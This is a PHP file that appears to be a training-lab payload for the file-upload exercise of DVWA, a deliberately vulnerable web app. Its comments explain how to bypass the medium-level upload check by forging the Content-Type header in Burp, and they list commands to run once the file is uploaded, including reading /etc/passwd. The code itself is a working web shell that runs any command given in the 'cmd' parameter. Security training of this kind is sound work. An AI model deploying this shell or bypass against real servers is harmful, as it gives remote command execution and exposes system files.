<?php
// SPTI Lab 14 — Web shell payload for the File Upload exercise (medium).
//
// Why this works on DVWA medium:
//   - The medium upload handler trusts the client-supplied Content-Type
//     header. We send the file with Content-Type: image/jpeg via Burp,
//     but the file body is PHP and the saved filename keeps its .php
//     extension — Apache then serves it through the PHP interpreter.
//
// How to use:
//   1) Upload this file via /DVWA/vulnerabilities/upload/ with Burp
//      intercept ON.
//   2) In the captured request, change Content-Type from
//      application/octet-stream (or whatever the browser set) to
//      image/jpeg, then forward.
//   3) Confirm the message "../../hackable/uploads/shell.php succesfully
//      uploaded!".
//   4) Trigger commands:
//        http://127.0.0.1/DVWA/hackable/uploads/shell.php?cmd=id
//        http://127.0.0.1/DVWA/hackable/uploads/shell.php?cmd=uname%20-a
//        http://127.0.0.1/DVWA/hackable/uploads/shell.php?cmd=cat%20/etc/passwd
?>
<pre><?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?></pre>
